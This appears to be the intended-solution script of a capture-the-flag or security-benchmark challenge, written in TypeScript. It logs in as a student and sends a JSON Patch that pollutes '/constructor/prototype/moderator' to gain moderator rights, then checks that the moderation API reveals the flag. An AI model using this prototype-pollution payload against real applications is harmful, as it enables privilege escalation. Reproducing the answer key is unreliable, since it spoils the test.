import { assert, type Ctx } from '../../cli/harness.ts';

export default async function intended(ctx: Ctx) {
  const c = await ctx.enter('u_student1');
  assert((await c.get('/workbench')).status === 200, 'workbench page renders');
  await c.req('/api/card', {
    method: 'PATCH',
    body: JSON.stringify([{ op: 'add', path: '/constructor/prototype/moderator', value: true }]),
  });
  const r = await c.get('/api/moderation');
  assert(
    r.text.includes(ctx.flag('u_student1')),
    'exploit must reveal this tenant flag: ' + r.text.slice(0, 600),
  );
}
